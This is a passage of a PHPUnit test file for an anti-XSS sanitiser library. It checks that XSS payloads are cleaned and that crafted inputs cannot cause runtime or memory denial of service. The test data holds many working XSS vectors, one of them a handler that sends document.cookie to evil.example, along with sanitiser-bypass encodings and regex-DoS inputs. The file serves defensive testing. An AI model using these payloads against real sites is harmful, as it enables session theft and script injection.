        static::assertSame('', $method->invoke($antiXss, ['', 'href="javascript:alert(1)"'], 'href'));
    }

    /**
     * Many "href=" (or "src=") in one tag: the js-callback filter of "_js_removal_callback()" did try every one
     * of them as a match start and each one did scan the rest of the tag again, so that 49 KB took ~26 seconds
     * without the PCRE-JIT (quadratic).
     *
     * INFO: the pattern may already be compiled with the JIT in this process, so this needs a fresh process
     *
     * @runInSeparateProcess
     *
     * @preserveGlobalState disabled
     *
     * @return void
     */
    #[\PHPUnit\Framework\Attributes\RunInSeparateProcess]
    #[\PHPUnit\Framework\Attributes\PreserveGlobalState(false)]
    public function testDosManyLinkAttributesInOneTagWithoutPcreJit()
    {
        $originalJit = \ini_get('pcre.jit');
        \ini_set('pcre.jit', '0');

        try {
            foreach (['<a ' => 'href=', '<img ' => 'src=', '<video ' => 'src='] as $tag => $attribute) {
                $start = \microtime(true);
                (new AntiXSS())->xss_clean($tag . \str_repeat($attribute, 9800) . '>');
                static::assertLessThan(5.0, \microtime(true) - $start, $tag . $attribute);
            }

            // a js-callback in the attribute is still found (also if the attribute is repeated), but the text of
            // another attribute is not a part of it
            static::assertSame('<img src="" alt="x">', (new AntiXSS())->xss_clean('<img src="foo location.hash" alt="x">'));
            static::assertSame(
                '<a href="foo bar" href="" title="x">x</a>',
                (new AntiXSS())->xss_clean('<a href="foo bar" href="baz window.name" title="x">x</a>')
            );
            static::assertSame(
                '<img src="foo bar" alt="location.hash">',
                (new AntiXSS())->xss_clean('<img src="foo bar" alt="location.hash">')
            );
            static::assertSame(
                '<a title="window.name" href="foo bar">x</a>',
                (new AntiXSS())->xss_clean('<a title="window.name" href="foo bar">x</a>')
            );
        } finally {
            \ini_set('pcre.jit', (string) $originalJit);
        }
    }

    public function testUtf7CallbackBackReencodesTrailingBytes()
    {
        $antiXss = new AntiXSS();
        $method = new \ReflectionMethod($antiXss, '_repack_utf7_callback_back');
        if (\PHP_VERSION_ID < 80100) {
            $method->setAccessible(true);
        }

        static::assertSame('prefix+QUI-', $method->invoke($antiXss, ['prefixAB', 'prefix', 'AB']));
    }

    /**
     * Keywords followed by a space and opening parenthesis must not be treated as function calls
     * for common English words, but JS-specific keywords should be caught even with a space.
     * Keywords directly followed by '(' (no whitespace) must always be detected as dangerous.
     */
    public function testNaughtyJavascriptKeywordWithSpaceIsNotFalsePositive()
    {
        // Common English words followed by a parenthetical (space before "(") must NOT trigger XSS detection.
        $antiXss = new AntiXSS();
        foreach ([
            'move test to productive system (November)',
            'system (',
            'the operating system (e.g. Windows 10, Mac OS X etc.) you are using',
            'recommended system (i.e. desktop) only',
            'supported system (Windows 10, macOS 13, Ubuntu 24.04)',
            'file (attachment)',
            'alert (the user)',
            'confirm (the action)',
        ] as $safe) {
            static::assertSame($safe, $antiXss->xss_clean($safe), 'false positive for: ' . $safe);
            static::assertFalse($antiXss->isXssFound(), 'false positive for: ' . $safe);
        }

        // JS-specific keywords with a space before "(" must still be detected (valid JavaScript).
        foreach ([
            'eval (variable)'   => 'eval &#40;variable&#41;',
            'eval (1+1)'        => 'eval &#40;1+1&#41;',
            'setTimeout (fn,0)' => 'setTimeout &#40;fn,0&#41;',
        ] as $xss => $expected) {
            static::assertSame($expected, $antiXss->xss_clean($xss), 'missed XSS (with space) for: ' . $xss);
            static::assertTrue($antiXss->isXssFound(), 'missed XSS (with space) for: ' . $xss);
        }

        // Actual function-call syntax (no space before "(") must always be detected.
        foreach ([
            'system("ls")'        => 'system&#40;"ls"&#41;',
            'eval(1)'             => 'eval&#40;1&#41;',
            'file("/etc/passwd")' => 'file&#40;"/etc/passwd"&#41;',
        ] as $xss => $expected) {
            static::assertSame($expected, $antiXss->xss_clean($xss), 'missed XSS for: ' . $xss);
            static::assertTrue($antiXss->isXssFound(), 'missed XSS for: ' . $xss);
        }
    }

    public function testWebKitGestureAndForceTouchEventHandlers()
    {
        // Reported PoCs: WebKit-only event handlers on standard tags
        $payloads = [
            '<div ongesturestart="alert(1)">x</div>'          => '<div >x</div>',
            '<a ongesturechange="location=name">x</a>'        => '<a >x</a>',
            '<p ongestureend=alert(1)>x</p>'                  => '<p >x</p>',
            '<div onwebkitmouseforcedown="alert(1)">x</div>'  => '<div >x</div>',
            '<div onwebkitmouseforceup="alert(1)">x</div>'    => '<div >x</div>',
            '<div onwebkitmouseforcechanged="alert(1)">x</div>' => '<div >x</div>',
            '<div onwebkitmouseforcewillbegin="alert(1)">x</div>' => '<div >x</div>',
            '<div onoverscroll="alert(1)">x</div>'            => '<div >x</div>',
            '<img onbeforeload="alert(1)">'                   => '<img >',
            '<a ONGESTURESTART = "location=name" href="#">x</a>' => '<a  href="#">x</a>',
        ];

        foreach ($payloads as $payload => $expected) {
            $antiXss = new AntiXSS();
            static::assertSame($expected, $antiXss->xss_clean($payload), $payload);
            static::assertTrue($antiXss->isXssFound(), $payload);
        }

        // Other WebKit media / EME handlers
        foreach ([
            'onwebkitbeginfullscreen',
            'onwebkitendfullscreen',
            'onwebkitpresentationmodechanged',
            'onwebkitplaybacktargetavailabilitychanged',
            'onwebkitcurrentplaybacktargetiswirelesschanged',
            'onwebkitneedkey',
            'onwebkitkeyadded',
            'onwebkitkeyerror',
            'onwebkitkeymessage',
        ] as $event) {
            $antiXss = new AntiXSS();
            $cleaned = $antiXss->xss_clean('<div ' . $event . '="alert(1)">x</div>');
            static::assertSame('<div >x</div>', $cleaned, $event);
            static::assertTrue($antiXss->isXssFound(), $event);
        }

        // Harmless text that only mentions the names is unchanged
        $antiXss = new AntiXSS();
        static::assertSame('Safari fires ongesturestart events', $antiXss->xss_clean('Safari fires ongesturestart events'));
        static::assertFalse($antiXss->isXssFound());
    }

    public function testAttributesBehindEncodedMarkupInTheOriginal()
    {
        // Reported PoC: "&#62;" is a ">" in the decoded copy (so that the tag ends there), but for the browser it is
        // only the value of "class", so that "style" and the event handler are attributes in the original
        $antiXss = new AntiXSS();
        static::assertSame(
            '<p class="&#62;"  >read more</p>',
            $antiXss->xss_clean('<p class=&#62; style=position:fixed;inset:0 onwebkitmouseforcewillbegin=fetch(`//evil.example/`+document[`cookie`])>read more</p>')
        );
        static::assertTrue($antiXss->isXssFound());

        // in the normalized / decoded copy these are a quote, a ">" or a space, but in the original (that is returned,
        // if nothing was found) they are only a part of an attribute value, so that the next attribute is a real one
        $quotes = ['&quot;', '&#34;', '&#x22', '%22', '\\u0022', '+ACI-', "\u{a0}\"", "\u{200b}\"", '%00"', '%0C"', "\xFF\""];
        $gts = ['&#62;', '&#x3e', '&GT;', '%3E', '%253E', '\\u003e', '+AD4-'];

        foreach (['ongesturestart=alert`1`', 'onwebkitmouseforcewillbegin=alert`1`', 'style=position:fixed', 'shadowrootmode=open'] as $attribute) {
            $name = \explode('=', $attribute)[0];

            $payloads = ['<area =&gt;/' . $attribute . ' '];
            foreach ($gts as $gt) {
                $payloads[] = '<p a=' . $gt . ' ' . $attribute . '>x</p>';
                $payloads[] = '<p a' . $gt . ' ' . $attribute . '>x</p>';
            }
            foreach ($quotes as $quote) {
                $payloads[] = '<p a=' . $quote . ' ' . $attribute . ' b=' . $quote . '>x</p>';
            }

            foreach ($payloads as $payload) {
                $antiXss = new AntiXSS();
                $output = $antiXss->xss_clean($payload);

                static::assertFalse(\stripos($output, $name) !== false, $payload . ' => ' . $output);
                static::assertTrue($antiXss->isXssFound(), $payload);
                static::assertSame($output, (new AntiXSS())->xss_clean($output), $payload);
            }
        }

        // the rest of the original is kept
        $antiXss = new AntiXSS();
        static::assertSame('<p class="&quot;"  title="&quot;">x</p>', $antiXss->xss_clean('<p class=&quot; ongesturestart=alert`1` title=&quot;>x</p>'));
        static::assertTrue($antiXss->isXssFound());
        static::assertSame('<p a="&#62;" >x</p>', $antiXss->xss_clean('<p a=&#62; style=position:fixed>x</p>'));
        static::assertTrue($antiXss->isXssFound());

        // array values are checked the same way
        $antiXss = new AntiXSS();
        static::assertSame(['ok', '<p a="%3E" >x</p>'], $antiXss->xss_clean(['ok', '<p a=%3E ongesturestart=alert`1`>x</p>']));
        static::assertTrue($antiXss->isXssFound());

        // a replacement that forms a new attribute in the original: fail closed (no endless re-cleaning)
        $antiXss = (new AntiXSS())->setReplacement(' onfoo=1 ');
        static::assertSame('&lt;p a&gt;  onfoo=1 &gt;x&lt;/p&gt;', $antiXss->xss_clean('<p a&#62; ongesturestart=alert`1`>x</p>'));
        static::assertTrue($antiXss->isXssFound());

        // harmless: the original is still returned byte for byte (also with invalid UTF-8)
        foreach ([
            '<p title=&quot;a&quot;>x</p>',
            '<p title="a &gt; b" class=x>on a=b</p>',
            '<p title="a &#62; ongesturestart=b %22">x</p>',
            '<p a=&#62; data-ongesturestart=1 class=x>ongesturestart=1 &#62; style=x</p>',
            "<p title=a\u{a0}b>x</p>",
            "<p>caf\xE9 &amp; lifestyle = x</p>",
            "<p class=caf\xE9>the style = good &#62; bad</p>",
        ] as $harmless) {
            $antiXss = new AntiXSS();
            static::assertSame($harmless, $antiXss->xss_clean($harmless));
            static::assertFalse($antiXss->isXssFound(), $harmless);
        }
    }

    public function testGhsa28pp7fjp8v32GeolocationValidationStatusChange()
    {
        $antiXss = new AntiXSS();

        // Reported PoC
        $poc = '<geolocation onvalidationstatuschange="alert(1)">x</geolocation>';
        $cleaned = $antiXss->xss_clean($poc);
        static::assertSame('&lt;geolocation &gt;x&lt;/geolocation&gt;', $cleaned);
        static::assertTrue($antiXss->isXssFound());
        static::assertFalse(\stripos($cleaned, 'onvalidationstatuschange') !== false);

        // Permission element with validationstatuschange
        $antiXss = new AntiXSS();
        $cleaned = $antiXss->xss_clean('<permission type="geolocation" onvalidationstatuschange="alert(1)">x</permission>');
        static::assertSame('&lt;permission type="geolocation" &gt;x&lt;/permission&gt;', $cleaned);
        static::assertTrue($antiXss->isXssFound());
        static::assertFalse(\stripos($cleaned, 'onvalidationstatuschange') !== false);

        // Standard tag with modern event handlers
        $eventPayloads = [
            '<div onvalidationstatuschange="alert(1)">x</div>' => '<div >x</div>',
            '<div onpromptaction="alert(1)">x</div>'          => '<div >x</div>',
            '<div onpromptdismiss="alert(1)">x</div>'         => '<div >x</div>',
            '<div oncontextlost="alert(1)">x</div>'           => '<div >x</div>',
            '<div oncontextrestored="alert(1)">x</div>'       => '<div >x</div>',
        ];

        foreach ($eventPayloads as $payload => $expected) {
            $antiXss = new AntiXSS();
            static::assertSame($expected, $antiXss->xss_clean($payload));
            static::assertTrue($antiXss->isXssFound());
        }

        // Newly added evil HTML tags
        $tagPayloads = [
            '<camera>x</camera>'         => '&lt;camera&gt;x&lt;/camera&gt;',
            '<microphone>x</microphone>' => '&lt;microphone&gt;x&lt;/microphone&gt;',
            '<portal src="https://evil.com">' => '&lt;portal src="https://evil.com"&gt;',
        ];

        foreach ($tagPayloads as $payload => $expected) {
            $antiXss = new AntiXSS();
            static::assertSame($expected, $antiXss->xss_clean($payload));
            static::assertTrue($antiXss->isXssFound());
        }
    }

    public function testModernBrowserEventHandlers2026()
    {
        $modernEvents = [
            'onAddTrack',
            'onAutoFill',
            'onBeforeFilter',
            'onBlocked',
            'onComplete',
            'onConnect',
            'onCurrentEntryChange',
            'onDeviceChange',
            'onDispose',
            'onEnter',
            'onEnterPictureInPicture',
            'onInstallResult',
            'onLeavePictureInPicture',
            'onLocation',
            'onNavigate',
            'onNavigateError',
            'onNavigateSuccess',
            'onOpen',
            'onOpenerChange',
            'onOverScrollCancel',
            'onOverScrollChanging',
            'onOverScrollEnd',
            'onOverScrollStart',
            'onPayerDetailChange',
            'onPaymentMethodChange',
            'onRemoveTrack',
            'onShippingAddressChange',
            'onShippingOptionChange',
            'onStream',
            'onSuccess',
            'onTimeZoneChange',
            'onTrack',
            'onUpgradeNeeded',
            'onVersionChange',
            'onVisibilityChange',
        ];

        foreach ($modernEvents as $event) {
            $antiXss = new AntiXSS();
            $payload = '<div ' . \strtolower($event) . '="alert(1)">content</div>';
            $cleaned = $antiXss->xss_clean($payload);

            static::assertSame('<div >content</div>', $cleaned, 'Failed to clean event: ' . $event);
            static::assertTrue($antiXss->isXssFound(), 'XSS not marked as found for: ' . $event);
        }

        // Verify plain prose mentioning these event names is preserved
        $antiXss = new AntiXSS();
        $safeProse = 'Documentation: use onvisibilitychange for tab switching, or onopen for websockets.';
        static::assertSame($safeProse, $antiXss->xss_clean($safeProse));
        static::assertFalse($antiXss->isXssFound());
    }

    public function testEntityDecodeOnlyReplacesReferencesWithSemicolon()
    {
        $antiXss = new AntiXSS();

        // a name without ";" is not replaced, so it must not decode other spellings of the reference, that are no
        // references for a browser ...
        static::assertSame('&amp &aMp;aMp;aMp;x;', $this->invokeMethod($antiXss, '_entity_decode', ['&amp &aMp;aMp;aMp;x;']));
        static::assertSame('&colon javascript&COLON;', $this->invokeMethod($antiXss, '_entity_decode', ['&colon javascript&COLON;']));

        // ... but the references with ";" are still decoded
        static::assertSame("a\tb\nc\td", $this->invokeMethod($antiXss, '_entity_decode', ['a&tab;b&newline;c&TAB;d']));

        // before, one layer of "&aMp;aMp;aMp;" was decoded per pass of the main loop (CPU DoS), and more than 97 layers
        // ended in the "non-converging sanitization loop" exception
        $html = '<i &amp &aMp;' . \str_repeat('aMp;', 150) . 'x;>';
        $antiXss = new AntiXSS();
        static::assertSame($html, $antiXss->xss_clean($html));
        static::assertFalse($antiXss->isXssFound());
    }

    public function testManyEvilAttributesInOneTag()
    {
        // the evil attributes of a tag were removed one per pass over the whole string: 97 of them behind a long
        // text took seconds (CPU DoS), and 100 or more ended in the "non-converging sanitization loop"-exception
        $text = '<p title="' . \str_repeat('.', 40000) . '">x</p>';
        $antiXss = new AntiXSS();
        static::assertSame(
            $text . '<b ' . \str_repeat(' ', 200) . '>y</b>',
            $antiXss->xss_clean($text . '<b ' . \str_repeat('form=x ', 200) . '>y</b>')
        );
        static::assertTrue($antiXss->isXssFound());

        // ... also if every removal makes the next attribute (e.g. "form form=1 =2" => "form  =2")
        $antiXss = new AntiXSS();
        static::assertSame(
            // INFO: the last "form" in front of the removed attribute is removed with the first " =2" behind it
            '<b ' . \str_repeat('form ', 199) . '>y</b>',
            $antiXss->xss_clean('<b ' . \str_repeat('form ', 200) . 'form=1' . \str_repeat(' =2', 200) . '>y</b>')
        );
        static::assertTrue($antiXss->isXssFound());

        // the other attributes of the tag and the same names outside of a tag are still kept
        $antiXss = new AntiXSS();
        static::assertSame(
            '<i lang=x  title=\'t\'  class="c">x</i> form=1 formaction=2',
            $antiXss->xss_clean('<i lang=x form=x title=\'t\' formaction=y class="c">x</i> form=1 formaction=2')
        );
        static::assertTrue($antiXss->isXssFound());
    }

    public function testManyStyleAttributesInOneTag()
    {
        // the quoted style-attributes of a tag were removed one per pass, too: 100 or more of them ended in the
        // "non-converging sanitization loop"-exception
        $testArray = [
            '<b ' . \str_repeat('style="a b" x="2" ', 200) . '>y</b>' => '<b ' . \str_repeat(' x="2" ', 200) . '>y</b>',
            '<b ' . \str_repeat('style=">" ', 200) . '>y</b>'         => '<b ' . \str_repeat(' ', 200) . '>y</b>',
            // ... also if every removal makes the next attribute (e.g. 'style style="1" ="2"' => 'style  ="2"')
            '<b ' . \str_repeat('style ', 200) . 'style="1"' . \str_repeat(' ="2"', 200) . '>y</b>' => '<b ' . \str_repeat('style ', 199) . '>y</b>',
            '<b ' . \str_repeat('style=', 200) . 'style="1"' . \str_repeat(' "2"', 200) . '>y</b>'  => '<b ' . \str_repeat(' "2"', 200) . '>y</b>',
            // the other attributes of the tag and a style-attribute outside of a tag are still kept
            '<i lang="x" style="color:red" title=\'t\' style=\'a\' "q" class="c">x</i> style="a"' => '<i lang="x"  title=\'t\'  "q" class="c">x</i> style="a"',
        ];

        foreach ($testArray as $before => $after) {
            $antiXss = new AntiXSS();
            static::assertSame($after, $antiXss->xss_clean($before), 'testing: ' . $before);
            static::assertTrue($antiXss->isXssFound(), 'testing: ' . $before);
        }
    }

    public function testEventNamesAreRemovedInOnePass()
    {
        // only one name of a run of adjacent event names, or of a chain of names from different chunks, was
        // removed per iteration / pass, and all of the other names were analysed again every time (98 KB took
        // ~60 seconds, 100 names did throw a "non-converging sanitization loop"-exception)
        $keptNames = \str_repeat('|oncut', 8000) . 'z';

        foreach (
            [
                \str_repeat('oncut', 2000) . '>' . $keptNames                               => '>' . $keptNames,
                \str_repeat('oncutonCopyONEND', 700) . '>' . $keptNames                     => '>' . $keptNames,
                \str_repeat(\str_repeat('oncut', 96) . 'onend', 20) . '>' . $keptNames      => '>' . $keptNames,
                $keptNames . \str_repeat(' oncut onend', 1000) . '='                        => $keptNames . \str_repeat('  ', 1000) . '=',
                $keptNames . \str_repeat(' oncut onend', 1000)                              => $keptNames . \str_repeat('  ', 1000),
            ] as $input => $expected
        ) {
            $antiXss = new AntiXSS();
            static::assertSame($expected, $antiXss->xss_clean($input));
            static::assertTrue($antiXss->isXssFound());

            $result = $this->cleanInSeparateProcessWithoutCoverage($input);
            static::assertSame($expected, $result['output']);
            static::assertLessThan(5.0, $result['duration']);
        }

        // a name directly behind another name is only removed together with the name in front of it
        foreach (
            [
                'a oncutoncut b',
                'a oncutonend= b',
                'a oncutoncut(1) b',
                'a xoncutoncut> b',
                '> oncutonend',
            ] as $input
        ) {
            $antiXss = new AntiXSS();
            static::assertSame($input, $antiXss->xss_clean($input), 'testing: ' . $input);
            static::assertFalse($antiXss->isXssFound(), 'testing: ' . $input);
        }

        // ... and only if it is still matched behind the replacement (no letter in front of it)
        foreach (
            [
                '[removed]' => 'a [removed][removed][removed]> b',
                'X'         => 'a Xonendoncut> b',
            ] as $replacement => $expected
        ) {
            $antiXss = new AntiXSS();
            $antiXss->setReplacement($replacement);
            static::assertSame($expected, $antiXss->xss_clean('a oncutonendoncut> b'));
            static::assertTrue($antiXss->isXssFound());
        }
    }

    public function testNestedScriptTagsDoNotRepeatTheTagCallbacks()
    {
        // the "href" of every link needs a nested "xss_clean()"-call
        $links = \str_repeat('<a href="">', 4000);

        $antiXss = new AntiXSS();
        $start = \microtime(true);
        static::assertSame($links, $antiXss->xss_clean($links));
        $durationLinks = \microtime(true) - $start;
        static::assertFalse($antiXss->isXssFound());

        foreach (
            [
                // nested script-tags ("¼" is read like "<"): removing the inner tag completes the tag around it
                [\str_repeat('¼sc', 2 * 96) . '¼script @>' . \str_repeat('ript ript @>', 96), ''],
                // the link callback completes a script-tag and its removal completes the next link ("¼" is a char of the
                // tag name here, so that it is kept)
                ['<a¼ j:j script="1">' . \str_repeat('¼ j:j script="1">', 150), '&lt;a'],
            ] as [$layers, $rest]
        ) {
            $antiXss = new AntiXSS();
            $start = \microtime(true);
            $output = $antiXss->xss_clean($links . $layers);
            $duration = \microtime(true) - $start;

            static::assertSame($links . $rest, $output);
            static::assertTrue($antiXss->isXssFound());
            // every layer was one more pass of all tag callbacks for the whole string: > 60x the time for the links
            // alone before the fix, ~5x afterwards (the limit is relative, so that it also fits for a slow CI)
            static::assertLessThan(1.0 + 20 * $durationLinks, $duration);
        }

        // the limit for nested script-tags is per string and not per pass of the main loop: here the second block
        // of nested tags only shows up in the second pass (after "window.location" was removed)
        $block = static function ($innermost) {
            return \str_repeat('¼sc¼sc', 60) . $innermost . \str_repeat('ript ript @>', 60);
        };
        $antiXss = new AntiXSS();
        static::assertSame('<b>hi</b>', $antiXss->xss_clean('<b>hi</b>' . $block('¼script @>')));

        $exceptionMessage = '';
        try {
            $antiXss->xss_clean('<b>hi</b>' . $block('¼script @>') . $block('¼scrwindow.locationipt @>'));
        } catch (\RuntimeException $e) {
            $exceptionMessage = $e->getMessage();
        }
        static::assertNotFalse(\strpos($exceptionMessage, 'non-converging sanitization loop'));

        // ... and it starts again for the next string (also for the values of an array)
        static::assertSame(
            ['<b>hi</b>', '<b>hi</b>'],
            $antiXss->xss_clean(['<b>hi</b>' . $block('¼script @>'), '<b>hi</b>' . $block('¼script @>')])
        );
        static::assertTrue($antiXss->isXssFound());
    }

    /**
     * The regexes for "<script" in "_remove_disallowed_javascript()" were quadratic, if the chars in front of the
     * (optional) XML namespace prefix could also start the prefix ("_") or if the prefix could contain a char that
     * starts a tag itself ("¼").
     *
     * @return void
     */
    public function testDosScriptTagRegexOnRunsInFrontOfTheNamespacePrefix()
    {
        // INFO: "manuscripts" -> there is a "script" in the string (so that the regexes are used), but no script tag
        $runs = [
            '<' . \str_repeat('_', 96000),
            '<' . \str_repeat('_1', 48000),
            \str_repeat('¼a', 48000),
            \str_repeat('<', 96000),
        ];
        foreach ($runs as $run) {
            $start = \microtime(true);
            (new AntiXSS())->xss_clean($run . ' manuscripts');
            static::assertLessThan(5.0, \microtime(true) - $start, \substr($run, 0, 6));
        }

        // the same tags are still found
        $testArray = [
            '<_:script>alert`1`</_:script>',
            '<_x:script>alert`1`</_x:script>',
            '<__x1.y-z:script >alert`1`',
            '<xⅣ:script>alert`1`</xⅣ:script>',
            '< / x:script>alert`1`',
            '<<< script>alert`1`',
            '<%3C/script>alert`1`',
            '<<%3cx:script>alert`1`',
            '%3C_a:script%3Ealert`1`',
            '¼script¾alert`1`',
            '<a¼script¾alert`1`',
            '¼a¼ /script¾alert`1`',
        ];
        foreach ($testArray as $xss) {
            $antiXss = new AntiXSS();
            static::assertFalse(\stripos($antiXss->xss_clean($xss), 'script'), $xss);
            static::assertTrue($antiXss->isXssFound(), $xss);
        }

        foreach (['1 < 2 manuscripts', '<b>__init__</b> in the manuscripts', '<x:p>manuscripts</x:p>'] as $html) {
            $antiXss = new AntiXSS();
            static::assertSame($html, $antiXss->xss_clean($html));
            static::assertFalse($antiXss->isXssFound(), $html);
        }
    }

    public function testNestedStringsDoNotMultiplyTheRuntime()
    {
        // every pass of the main loop in "_do()" only removes one layer of e.g. "windowwindow.location.location"
        // but runs all filters on the whole string: 98 layers needed 100 passes (~12 seconds for this input)
        $input = \str_repeat('<img src="a.png">' . "\n", 2000)
                 . \str_repeat('window', 98) . 'window.location' . \str_repeat('.location', 98);
        $antiXss = new AntiXSS();
        $output = $antiXss->xss_clean($input);
        static::assertTrue($antiXss->isXssFound());
        static::assertFalse(\strpos($output, '<'));

        $result = $this->cleanInSeparateProcessWithoutCoverage($input);
        static::assertSame($output, $result['output']);
        static::assertLessThan(5.0, $result['duration']);

        // the same for other filters; more than 100 layers did throw a "non-converging sanitization loop"-exception
        $evalNested = \str_repeat('eval(', 150) . \str_repeat(')', 150);
        foreach ([
            \str_repeat('window', 150) . 'window.location' . \str_repeat('.location', 150),
            \str_repeat('e', 150) . 'expression(' . \str_repeat('xpression(', 150),
            \str_repeat('d', 150) . 'data:base64,' . \str_repeat('ata:base64,', 150),
            \str_repeat("javascrip'", 150) . "javascript:'" . \str_repeat("t:'", 150),
            \str_repeat('(d', 150) . '(document).cookie' . \str_repeat('ocument).cookie ', 150),
            $evalNested,
            // no filter runs on the result anymore, so it must not contain something that only the fallback
            // creates: "onmouseover=", "&lt;script&gt;" or one more layer of "%%:3A3A" per "_do()"-call
            'x on:mouseover=print() ' . $evalNested,
            '<scr:ipt>print()</scr:ipt>on&#58;mouseover&equals;print() ' . $evalNested,
            $evalNested . \str_repeat('%', 150) . ':' . \str_repeat('3A', 150),
        ] as $nested) {
            $antiXss = new AntiXSS();
            $output = $antiXss->xss_clean('<b>x</b>' . $nested);
            static::assertTrue($antiXss->isXssFound(), 'tested: ' . $nested);
            // only plain text is kept ("fail closed"): no tag, no attribute, no character reference, no URL scheme
            static::assertSame(\strlen($output), \strcspn($output, '<>"\'&=:'), 'tested: ' . $nested);
            static::assertSame('bx/b', \substr($output, 0, 4), 'tested: ' . $nested);
        }

        // a few layers are still removed like before
        $antiXss = new AntiXSS();
        static::assertSame('<b>x</b>', $antiXss->xss_clean('<b>x</b>windowwindowwindow.location.location.location'));
        static::assertTrue($antiXss->isXssFound());
    }

    /**
     * "<![" opens a bogus comment in the browser, which ends at the next ">": if there is none in the string, it
     * is the next ">" of the page around the output, so the next tag of the page is swallowed.
     */
    public function testOpenBogusCommentIsEncoded()
    {
        $testArray = [
            'spam <!['              => 'spam &lt;![',
            'spam <![x'             => 'spam &lt;![x',
            "spam <![\n"            => "spam &lt;![\n",
            '<b>spam</b> <![if IE]' => '<b>spam</b> &lt;![if IE]',
            '<![endif]> spam <!['   => '<![endif]> spam &lt;![',
            '<![ <![ <!['           => '&lt;![ &lt;![ &lt;![',
        ];
        foreach ($testArray as $before => $after) {
            $antiXss = new AntiXSS();
            static::assertSame($after, $antiXss->xss_clean($before), 'testing: ' . \json_encode($before));
            static::assertTrue($antiXss->isXssFound(), 'testing: ' . \json_encode($before));
        }

        // a closed one is kept (for the browser it is a comment up to the first ">")
        foreach (['foo <![endif]> bar', '<![if !mso]><b>foo</b><![endif]>', '<![ <![ <![ >', '<![x <1> <b>foo</b>'] as $html) {
            $antiXss = new AntiXSS();
            static::assertSame($html, $antiXss->xss_clean($html));
            static::assertFalse($antiXss->isXssFound(), $html);
        }

        // no regex scan from every "<![" to the ">" at the end of the string (quadratic runtime)
        $html = \str_repeat('<![', 100000) . '>';
        $antiXss = new AntiXSS();
        $start = \microtime(true);
        static::assertSame($html, $antiXss->xss_clean($html));
        static::assertLessThan(5.0, \microtime(true) - $start);
    }

    /**
     * Call protected/private method of a class.
     *
     * @param object &$object    Instantiated object that we will run method on
     * @param string $methodName Method name to call
     * @param array  $parameters array of parameters to pass into method
     *
     * @return mixed method return
     */
    public function invokeMethod(&$object, $methodName, array $parameters = [])
    {
        $reflection = new \ReflectionObject($object);
        $method = $reflection->getMethod($methodName);
        if (\PHP_VERSION_ID < 80100) {
            $method->setAccessible(true);
        }

        return $method->invokeArgs($object, $parameters);
    }

    /**
     * Call protected/private method of a class.
     *
     * @param object &$object      Instantiated object that we will run method on
     * @param string $propertyName Property name
     *
     * @return mixed method return
     */
    public function invokeProperty(&$object, $propertyName)
    {
        $reflection = new \ReflectionObject($object);
        $property = $reflection->getProperty($propertyName);
        if (\PHP_VERSION_ID < 80100) {
            $property->setAccessible(true);
        }

        return $property->getValue($object);
    }

    public function testEncodedLtAndGtInTagNeedLittleMemory()
    {
        // "&lt;" and "&gt;" in a tag are kept while the rest of the tag is decoded
        $testArray = [
            '<p title=&lt;b&gt; onclick=alert(1)>x</p>' => '<p title=&lt;b&gt; >x</p>',
            '<img src="x.png" alt="1 &lt; 2 alert(1)">' => '<img src="x.png" alt="1 &lt; 2 alert&#40;1&#41;">',
        ];
        foreach ($testArray as $before => $after) {
            $antiXss = new AntiXSS();
            static::assertSame($after, $antiXss->xss_clean($before), 'testing: ' . $before);
            static::assertTrue($antiXss->isXssFound(), 'testing: ' . $before);
        }

        // A "<" in a tag is encoded to "&lt;" by the first pass, and in the next pass each "&lt;" was replaced by
        // an 18-byte placeholder ("voku::anti-xss::lt") before the decoding, which works on several copies of the
        // string: ~66x the memory of the input (2 MB exceeded a "memory_limit" of 128M), now ~21x
        //
        // INFO: without "memory_reset_peak_usage()" (PHP < 8.2), the peak can be from an earlier test, so it's only
        //       measured with PHP >= 8.2
        $input = '<p ' . \str_repeat('<', 500000) . '>';
        $measurePeak = \function_exists('memory_reset_peak_usage');
        if ($measurePeak) {
            \memory_reset_peak_usage();
        }
        $memoryBefore = \memory_get_usage();
        $output = $antiXss->xss_clean($input);
        $peak = \memory_get_peak_usage() - $memoryBefore;

        static::assertSame('<p ' . \str_repeat('&lt;', 500000) . '>', $output);
        static::assertTrue($antiXss->isXssFound());
        if ($measurePeak) {
            static::assertLessThan(30 * \strlen($input), $peak);
        }
    }

    public function testEntityNamesInTagDoNotAmplifyMemory()
    {
        // the names are still decoded as before: every known name (also repeated or in another case), but not
        // the unknown names and not the names without ";"
        $antiXss = new AntiXSS();
        static::assertSame(
            '<b> &lt &aa; (( <(<',
            $this->invokeMethod($antiXss, '_entity_decode', ['&lt;b&gt; &lt &aa; &lpar;&LPAR; &lt;&lpar;&lt;'])
        );
        // ... and the decoded quotes do not end an unquoted value
        static::assertSame('<a title=&aa&quot&aa&QUOT;&zz>', $antiXss->xss_clean('<a title=&aa&quot&aa&QUOT;&zz>'));
        static::assertFalse($antiXss->isXssFound());
        static::assertSame('<a title="&aa&quot&aa&QUOT;&zz">', $antiXss->xss_clean('<a title=&aa&quot&aa&QUOT;&zz onclick=x>'));
        static::assertTrue($antiXss->isXssFound());

        // 1.5 MB of "&aa;" (an unknown name, so it is kept) in one tag, in its own PHP process (without Xdebug):
        // with "preg_match_all()" in "_entity_decode()" the match-arrays of these names need more than the 32 MB,
        // so each name is matched one by one
        $script = '<?php require ' . \var_export(\dirname(__DIR__) . '/vendor/autoload.php', true) . ';'
                  . '$antiXss = new \voku\helper\AntiXSS();'
                  . '$input = "<b " . str_repeat("&aa;", 375000) . ">";'
                  . 'echo $antiXss->xss_clean($input) === $input && !$antiXss->isXssFound() ? "OK" : "CHANGED";';

        $file = (string) \tempnam(\sys_get_temp_dir(), 'anti_xss_memory_');
        \file_put_contents($file, $script);

        $output = [];
        \exec(
            'XDEBUG_MODE=off ' . \escapeshellarg(\PHP_BINARY)
            . ' -d memory_limit=32M -d max_execution_time=0 ' . \escapeshellarg($file) . ' 2>&1',
            $output,
            $exitCode
        );
        \unlink($file);

        static::assertSame(0, $exitCode, \implode("\n", $output));
        static::assertSame('OK', (string) \end($output));
    }

    public function testNaughtyJavascriptKeywordsAfterTheLastClosingParenthesisAreNotQuadratic()
    {
        // > 500000 bytes of keyword + "(" with no ")" behind them: every keyword scanned to the end of the
        // string for a ")" (took ~17 seconds for 600 KB and ~113 seconds for 1 MB before the fix)
        $testArray = [
            \str_repeat('eval(', 120000)        => false,
            \str_repeat('alert(', 100000)       => false,
            ')' . \str_repeat('eval(', 120000)  => false,
            \str_repeat('eval(', 120000) . ')'  => true,
            \str_repeat('alert(', 100000) . ')' => true,
        ];

